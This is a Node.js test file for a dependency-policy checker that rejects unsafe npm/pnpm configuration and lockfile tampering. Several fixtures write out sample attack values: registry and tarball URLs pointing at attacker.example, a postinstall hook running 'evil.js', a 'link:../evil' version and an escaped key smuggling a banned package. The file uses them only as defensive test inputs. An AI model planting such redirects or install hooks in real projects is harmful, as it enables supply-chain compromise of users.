// Tests for the dependency policy check. Run: node --test scripts/
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { after, beforeEach, describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

import {
  checkPolicy,
  EXACT_VERSION,
  nameFromLockKey,
  parseLockfile,
  parseWorkspaceYaml,
} from './check-dependency-policy.mjs';

const webDir = join(dirname(fileURLToPath(import.meta.url)), '..');
const scratch = [];

/** Copies the real policy files into a temp dir so each test can mutate them. */
function fixture() {
  const dir = mkdtempSync(join(tmpdir(), 'goldmark-policy-'));
  scratch.push(dir);
  for (const file of ['package.json', 'dependency-allowlist.json', 'pnpm-workspace.yaml', '.npmrc', 'pnpm-lock.yaml']) {
    try {
      cpSync(join(webDir, file), join(dir, file));
    } catch {
      // pnpm-lock.yaml may not exist before the first install.
    }
  }
  return dir;
}

function editJson(dir, file, mutate) {
  const path = join(dir, file);
  const data = JSON.parse(readFileSync(path, 'utf8'));
  mutate(data);
  writeFileSync(path, JSON.stringify(data, null, 2));
}

function editText(dir, file, mutate) {
  const path = join(dir, file);
  writeFileSync(path, mutate(readFileSync(path, 'utf8')));
}

after(() => {
  for (const dir of scratch) rmSync(dir, { recursive: true, force: true });
});

describe('repository policy files', () => {
  it('pass the policy check as committed', () => {
    assert.deepEqual(checkPolicy(webDir), []);
  });
});

describe('direct dependencies', () => {
  let dir;
  beforeEach(() => {
    dir = fixture();
  });

  it('fails when a runtime dependency is not allow-listed', () => {
    editJson(dir, 'package.json', (p) => {
      p.dependencies = { ...p.dependencies, 'left-pad': '1.3.0' };
    });
    const errors = checkPolicy(dir);
    assert.ok(
      errors.some((e) => e.includes('"left-pad" is not in dependency-allowlist.json')),
      errors.join('\n'),
    );
  });

  it('fails when a dev dependency is not allow-listed', () => {
    editJson(dir, 'package.json', (p) => {
      p.devDependencies = { ...p.devDependencies, 'is-odd': '3.0.1' };
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('"is-odd" is not in dependency-allowlist.json')));
  });

  it('fails when a dev-only tool is added as a runtime dependency', () => {
    editJson(dir, 'package.json', (p) => {
      p.dependencies = { ...p.dependencies, vite: '1.0.0' };
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('"vite" is allow-listed as dev, not runtime')));
  });

  it('fails on version ranges and non-registry specs', () => {
    editJson(dir, 'package.json', (p) => {
      p.dependencies = { ...p.dependencies, react: '^19.0.0', 'react-dom': 'github:facebook/react' };
    });
    const errors = checkPolicy(dir);
    assert.ok(errors.some((e) => e.includes('"react" must be pinned')));
    assert.ok(errors.some((e) => e.includes('"react-dom" must be pinned')));
  });

  it('fails on banned SSR/RSC packages even if someone allow-lists them', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.runtime.next = { justification: 'trying to sneak SSR in' };
    });
    editJson(dir, 'package.json', (p) => {
      p.dependencies = { ...p.dependencies, next: '15.0.0' };
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('banned package "next"')));
  });

  it('fails on install lifecycle scripts', () => {
    editJson(dir, 'package.json', (p) => {
      p.scripts = { ...p.scripts, postinstall: 'node evil.js' };
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('lifecycle script "postinstall"')));
  });

  it('fails when the pnpm version is not pinned with a hash', () => {
    editJson(dir, 'package.json', (p) => {
      p.packageManager = 'pnpm@11.28.5';
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('"packageManager" must pin pnpm')));
  });
});

describe('pnpm and npm settings', () => {
  let dir;
  beforeEach(() => {
    dir = fixture();
  });

  for (const key of ['minimumReleaseAge', 'ignoreScripts', 'strictDepBuilds', 'trustPolicy', 'blockExoticSubdeps']) {
    it(`fails when ${key} is removed`, () => {
      editText(dir, 'pnpm-workspace.yaml', (t) =>
        t
          .split('\n')
          .filter((l) => !l.startsWith(`${key}:`))
          .join('\n'),
      );
      assert.ok(checkPolicy(dir).some((e) => e.includes(`"${key}" must be`)));
    });
  }

  it('fails when the release-age delay is shortened', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace('minimumReleaseAge: 10080', 'minimumReleaseAge: 60'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('"minimumReleaseAge" must be >= 10080')));
  });

  it('fails when a policy exclusion is added', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => `${t}\nminimumReleaseAgeExclude:\n  react: 'true'\n`);
    assert.ok(
      checkPolicy(dir).some((e) => e.includes('"minimumReleaseAgeExclude" is not on the reviewed settings list')),
    );
  });

  it('fails when pnpm-workspace.yaml adds registries', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => `${t}\nregistries:\n  '@playwright': https://attacker.example/\n`);
    assert.ok(checkPolicy(dir).some((e) => e.includes('"registries" is not on the reviewed settings list')));
  });

  it('fails on a scoped registry override in .npmrc', () => {
    editText(dir, '.npmrc', (t) => `${t}@playwright:registry=https://attacker.example/\n`);
    assert.ok(checkPolicy(dir).some((e) => e.includes('.npmrc: "@playwright:registry" is not allowed')));
  });

  it('fails on auth tokens, custom CAs or disabled TLS checks in .npmrc', () => {
    editText(dir, '.npmrc', (t) => `${t}//registry.npmjs.org/:_authToken=abc\nstrict-ssl=false\ncafile=/tmp/ca.pem\n`);
    const errors = checkPolicy(dir);
    for (const key of ['//registry.npmjs.org/:_authToken', 'strict-ssl', 'cafile']) {
      assert.ok(
        errors.some((e) => e.includes(`.npmrc: "${key}" is not allowed`)),
        key,
      );
    }
  });

  it('fails when engine-strict is turned off in .npmrc', () => {
    editText(dir, '.npmrc', (t) => t.replace('engine-strict=true', 'engine-strict=false'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('.npmrc: "engine-strict" must be "true"')));
  });

  it('fails when a build script is approved without an allow-list entry', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace('allowBuilds: {}', 'allowBuilds:\n  esbuild: true'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('build scripts for "esbuild" are allowed but not approved')));
  });

  it('accepts an explicitly denied build script', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace('allowBuilds: {}', 'allowBuilds:\n  esbuild: false'));
    assert.deepEqual(checkPolicy(dir), []);
  });

  it('fails when .npmrc stops ignoring scripts', () => {
    editText(dir, '.npmrc', (t) => t.replace('ignore-scripts=true', 'ignore-scripts=false'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('.npmrc: "ignore-scripts"')));
  });
});

describe('overrides', () => {
  let dir;
  beforeEach(() => {
    dir = fixture();
  });
  const override = '  minimatch: 11.0.9';

  it('fails when an override is not allow-listed', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(override, `${override}\n  react: 19.0.0`));
    assert.ok(
      checkPolicy(dir).some((e) => e.includes('override "react" is not in dependency-allowlist.json "overrides"')),
    );
  });

  it('fails when an override is not the exact version the allow-list names', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(override, '  minimatch: ^11.0.1'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('override "minimatch" must be the exact version')));
  });

  it('fails on an override with a selector', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(override, '  eslint>minimatch: 11.0.9'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('override "eslint>minimatch" is not in')));
  });

  it('fails when an allow-listed override is no longer in pnpm-workspace.yaml', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(`overrides:\n${override}`, ''));
    assert.ok(checkPolicy(dir).some((e) => e.includes('override "minimatch" isn\'t in pnpm-workspace.yaml')));
  });

  it('fails when an override has no reason or no removal condition', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      delete a.overrides.minimatch.remove;
      a.overrides.minimatch.justification = '';
    });
    const errors = checkPolicy(dir);
    assert.ok(errors.some((e) => e.includes('override "minimatch" needs "remove"')));
    assert.ok(errors.some((e) => e.includes('override "minimatch" needs "justification"')));
  });

  it('fails when the lockfile forces something else', () => {
    editText(dir, 'pnpm-lock.yaml', (t) => t.replace(`overrides:\n${override}`, 'overrides:\n  minimatch: 11.0.8'));
    assert.ok(checkPolicy(dir).some((e) => e.includes('its "overrides" differ from pnpm-workspace.yaml')));
  });

  it('fails on a banned package even as an allow-listed override', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.overrides.next = { version: '15.0.0', justification: 'a test of the ban', remove: 'a test of the ban' };
    });
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(override, `${override}\n  next: 15.0.0`));
    assert.ok(checkPolicy(dir).some((e) => e.includes('Next.js')));
  });
});

describe('audit exceptions', () => {
  let dir;
  const ignored = '    - GHSA-fc5q-39xc-vjpf';
  // The committed files hold no exception (picomatch's went on 2026-12-03, after GitHub withdrew its advisory), so each
  // test starts from one as a reviewed entry reads, due for review within the 30 days the check allows. It is for the
  // first package the lockfile holds at exactly one version that the rule accepts (x.y.z, no prerelease), at that
  // version, so neither an update nor the shape of any one package changes what these tests check.
  let pkg;
  let locked;
  beforeEach(() => {
    dir = fixture();
    const { versions } = parseLockfile(readFileSync(join(dir, 'pnpm-lock.yaml'), 'utf8'));
    const single = [...versions].find(([, held]) => held.size === 1 && EXACT_VERSION.test([...held][0]));
    assert.ok(single, 'the lockfile holds no package at exactly one plain version');
    pkg = single[0];
    [locked] = single[1];
    editText(dir, 'pnpm-workspace.yaml', (t) => `${t.trimEnd()}\n\nauditConfig:\n  ignoreGhsas:\n${ignored}\n`);
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.auditIgnores['GHSA-fc5q-39xc-vjpf'] = {
        package: pkg,
        version: locked,
        reviewBy: new Date(Date.now() + 20 * 86_400_000).toISOString().slice(0, 10),
        justification: 'An exception for the tests of the rules.',
        remove: 'When these tests no longer need one.',
        approvedBy: 'The tests.',
      };
    });
  });

  it('fails when an advisory is ignored without an allow-list entry', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(ignored, `${ignored}\n    - GHSA-g3hv-75wg-m249`));
    assert.ok(
      checkPolicy(dir).some((e) =>
        e.includes('audit exception "GHSA-g3hv-75wg-m249" is not in dependency-allowlist.json "auditIgnores"'),
      ),
    );
  });

  it('fails when an allow-listed exception is no longer ignored', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) => t.replace(`\n${ignored}`, ''));
    assert.ok(
      checkPolicy(dir).some((e) =>
        e.includes('"GHSA-fc5q-39xc-vjpf" isn\'t in pnpm-workspace.yaml auditConfig.ignoreGhsas'),
      ),
    );
  });

  it('fails when an exception has no reason or no removal condition', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      delete a.auditIgnores['GHSA-fc5q-39xc-vjpf'].remove;
      a.auditIgnores['GHSA-fc5q-39xc-vjpf'].justification = '';
    });
    const errors = checkPolicy(dir);
    assert.ok(errors.some((e) => e.includes('"GHSA-fc5q-39xc-vjpf" needs "remove"')));
    assert.ok(errors.some((e) => e.includes('"GHSA-fc5q-39xc-vjpf" needs "justification"')));
  });

  it('fails on an ID that is not a GitHub advisory ID', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.auditIgnores['CVE-2026-112366'] = a.auditIgnores['GHSA-fc5q-39xc-vjpf'];
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('"CVE-2026-112366" must be a GitHub advisory ID')));
  });

  it('fails once the lockfile holds the package at another version', () => {
    editText(dir, 'pnpm-lock.yaml', (t) => t.replaceAll(`${pkg}@${locked}`, `${pkg}@99.0.0`));
    assert.ok(
      checkPolicy(dir).some((e) =>
        e.includes(
          `is for ${pkg} ${locked}, but the lockfile has 99.0.0; re-check the advisory, then remove or update the entry`,
        ),
      ),
    );
  });

  it('fails when the entry names a version or a package the lockfile does not have', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.auditIgnores['GHSA-fc5q-39xc-vjpf'].version = '0.0.1';
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes(`is for ${pkg} 0.0.1, but the lockfile has ${locked}`)));
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.auditIgnores['GHSA-fc5q-39xc-vjpf'].package = 'left-pad';
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('is for left-pad 0.0.1, but the lockfile has none')));
  });

  it('fails once the review date has passed, and on a date more than 30 days away or missing', () => {
    const reviewBy = JSON.parse(readFileSync(join(dir, 'dependency-allowlist.json'), 'utf8')).auditIgnores[
      'GHSA-fc5q-39xc-vjpf'
    ].reviewBy;
    const day = (offset) => new Date(Date.parse(`${reviewBy}T12:00:00Z`) + offset * 86_400_000);
    assert.ok(!checkPolicy(dir, { now: day(0) }).some((e) => e.includes('reviewed by')));
    assert.ok(
      checkPolicy(dir, { now: day(1) }).some((e) =>
        e.includes(`"GHSA-fc5q-39xc-vjpf" was to be reviewed by ${reviewBy}; re-check the advisory`),
      ),
    );
    // The image build alone skips the passed date, so an image still builds after it.
    assert.ok(!checkPolicy(dir, { now: day(1), reviewDates: false }).some((e) => e.includes('reviewed by')));
    assert.ok(checkPolicy(dir, { now: day(-31) }).some((e) => e.includes('more than 30 days away')));
    editJson(dir, 'dependency-allowlist.json', (a) => {
      delete a.auditIgnores['GHSA-fc5q-39xc-vjpf'].reviewBy;
    });
    assert.ok(checkPolicy(dir).some((e) => e.includes('"GHSA-fc5q-39xc-vjpf" needs "reviewBy"')));
    // A day that doesn't exist is no date, even where it would sort inside the window.
    for (const bad of ['2026-11-31', '2026-12-00', '2026-02-29', '2026-13-01', '2026-12-1']) {
      editJson(dir, 'dependency-allowlist.json', (a) => {
        a.auditIgnores['GHSA-fc5q-39xc-vjpf'].reviewBy = bad;
      });
      assert.ok(
        checkPolicy(dir, { now: new Date('2026-11-20T12:00:00Z') }).some((e) =>
          e.includes('"GHSA-fc5q-39xc-vjpf" needs "reviewBy", a date (YYYY-MM-DD)'),
        ),
        bad,
      );
    }
  });

  it('fails on a passed review date, unless run as the image build does', () => {
    editJson(dir, 'dependency-allowlist.json', (a) => {
      a.auditIgnores['GHSA-fc5q-39xc-vjpf'].reviewBy = '2026-01-05';
    });
    const run = (...flags) =>
      spawnSync(process.execPath, [join(webDir, 'scripts', 'check-dependency-policy.mjs'), dir, ...flags], {
        encoding: 'utf8',
      });
    const standard = run();
    assert.equal(standard.status, 1);
    assert.match(standard.stderr, /was to be reviewed by 2026-01-05/);
    assert.equal(run('--skip-review-dates').status, 0);
  });

  it('fails on any other audit setting', () => {
    editText(dir, 'pnpm-workspace.yaml', (t) =>
      t.replace('auditConfig:\n', 'auditConfig:\n  ignoreCves:\n    - CVE-2026-112366\n'),
    );
    assert.ok(checkPolicy(dir).some((e) => e.includes('auditConfig may hold only "ignoreGhsas"')));
  });
});

describe('lockfile', () => {
  const lockPath = join(webDir, 'pnpm-lock.yaml');
  const committed = readFileSync(lockPath, 'utf8');

  it('parses the committed lockfile without errors and sees every package', () => {
    const { errors, names } = parseLockfile(committed);
    assert.deepEqual(errors, []);
    for (const name of ['react', 'react-dom', 'vite', '@playwright/test', 'rolldown']) assert.ok(names.has(name), name);
  });

  it('extracts scoped and unscoped package names', () => {
    assert.equal(nameFromLockKey('@types/react@19.0.0'), '@types/react');
    assert.equal(nameFromLockKey('react-dom@19.0.0(react@19.0.0)'), 'react-dom');
  });

  // Each case is a spelling YAML (and pnpm) would accept but that is not canonical, or a
  // payload hidden in a canonical-looking file. All must fail rather than be read differently.
  for (const [name, mutate, expected] of [
    ['quoted section keys', (t) => t.replace('\npackages:', "\n'packages':"), 'quoted key "packages"'],
    [
      're-indented entries',
      (t) => t.replace("\n  '@cacheable/memory@2.2.0':", "\n   '@cacheable/memory@2.2.0':"),
      'odd indentation',
    ],
    [
      'an entry nested under another',
      (t) => t.replace('\n  acorn@8.19.0: {}', '\n    acorn@8.19.0: {}'),
      'unexpected key',
    ],
    [
      'an extra top-level key',
      (t) => `${t}\npatchedDependencies:\n  react: patches/react.patch\n`,
      'unexpected key "patchedDependencies"',
    ],
    [
      'a duplicate key',
      (t) => t.replace('\n  acorn@8.19.0: {}', '\n  acorn@8.19.0: {}\n  acorn@8.19.0: {}'),
      'duplicate key',
    ],
    [
      'anchors and aliases',
      (t) => t.replace('autoInstallPeers: true', 'autoInstallPeers: &x true'),
      'must be true or false',
    ],
    ['a second YAML document', (t) => `${t}\n---\npackages: {}\n`, 'not a canonical'],
    ['tabs', (t) => t.replace('  autoInstallPeers', '\tautoInstallPeers'), 'tabs'],
    [
      'a flow-style packages section',
      (t) => t.replace('\npackages:\n', '\npackages: {next@15.0.0: {}}\n'),
      'must be a block',
    ],
    [
      'a quoted resolution key pointing at a tarball',
      (t) =>
        t.replace(
          /\n {4}resolution: \{integrity: (sha512-[^}]+)\}/,
          "\n    'resolution': {tarball: https://attacker.example/pkg.tgz, integrity: $1}",
        ),
      'quoted key "resolution"',
    ],
    [
      'a tarball next to the integrity',
      (t) =>
        t.replace(
          /\n {4}resolution: \{integrity: (sha512-[^}]+)\}/,
          '\n    resolution: {integrity: $1, tarball: https://attacker.example/x.tgz}',
        ),
      'canonical registry resolution',
    ],
    [
      'a double-quoted, escaped package key',
      (t) => t.replace("\n  '@cacheable/memory@2.2.0':", '\n  "\\x6eext@15.0.0":'),
      'not a canonical',
    ],
    ['a protocol in a version', (t) => t.replace(/(\n {8}version: )19\.3\.0/, '$1link:../evil'), 'plain version'],
    [
      'an unknown package field',
      (t) => t.replace('\n    hasBin: true', '\n    hasBin: true\n    postinstall: evil'),
      'unexpected key "postinstall"',
    ],
  ]) {
    it(`fails on ${name}`, () => {
      const dir = fixture();
      editText(dir, 'pnpm-lock.yaml', mutate);
      const errors = checkPolicy(dir);
      assert.ok(
        errors.some((e) => e.includes(expected)),
        errors.join('\n'),
      );
    });
  }

  it('fails on banned packages anywhere in the lockfile, including aliases and peer names', () => {
    const dir = fixture();
    editText(dir, 'pnpm-lock.yaml', (t) =>
      t
        .replace('\n  acorn@8.19.0: {}', '\n  acorn@8.19.0:\n    dependencies:\n      innocent: next@15.0.0')
        .replace('\nsnapshots:\n', "\nsnapshots:\n\n  '@remix-run/node@2.0.0': {}\n"),
    );
    const errors = checkPolicy(dir);
    assert.ok(
      errors.some((e) => e.includes('banned package "next"')),
      errors.join('\n'),
    );
    assert.ok(
      errors.some((e) => e.includes('banned package "@remix-run/node"')),
      errors.join('\n'),
    );
  });
});

describe('workspace yaml reader', () => {
  it('reads scalars, block maps and empty maps', () => {
    const { settings, errors } = parseWorkspaceYaml(
      "# c\nminimumReleaseAge: 10080 # seven days\nallowBuilds:\n  esbuild: false\nsavePrefix: ''\nempty: {}\n",
    );
    assert.deepEqual(errors, []);
    assert.equal(settings.minimumReleaseAge, '10080');
    assert.deepEqual(settings.allowBuilds, { esbuild: 'false' });
    assert.equal(settings.savePrefix, '');
    assert.deepEqual(settings.empty, {});
  });

  it('reads a list in a block map', () => {
    const { settings, errors } = parseWorkspaceYaml(
      "auditConfig:\n  ignoreGhsas:\n    - GHSA-fc5q-39xc-vjpf\nsavePrefix: ''\n",
    );
    assert.deepEqual(errors, []);
    assert.deepEqual(settings.auditConfig, { ignoreGhsas: ['GHSA-fc5q-39xc-vjpf'] });
    assert.equal(settings.savePrefix, '');
  });
});
